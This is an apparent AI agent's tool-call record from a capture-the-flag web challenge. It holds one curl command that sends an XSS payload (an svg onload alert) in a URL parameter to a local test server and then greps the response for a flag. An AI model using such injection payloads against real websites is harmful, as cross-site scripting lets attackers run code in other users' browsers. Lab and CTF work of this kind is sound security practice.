# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, capture full response body and grep for flag or CTF pattern","directly_call_identifier":"curl_full_response_flag_check","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"curl -s -i 'http://127.0.0.1:32806/page?name=%3Csvg%20onload%3Dalert(%27XSS%27)%3E' | tee /tmp/xss_resp.txt; echo '---GREP_FLAG---'; grep -iE 'flag|ctf|\\{.*\\}' /tmp/xss_resp.txt || echo 'NO_FLAG_FOUND'","timeout":15}}
```

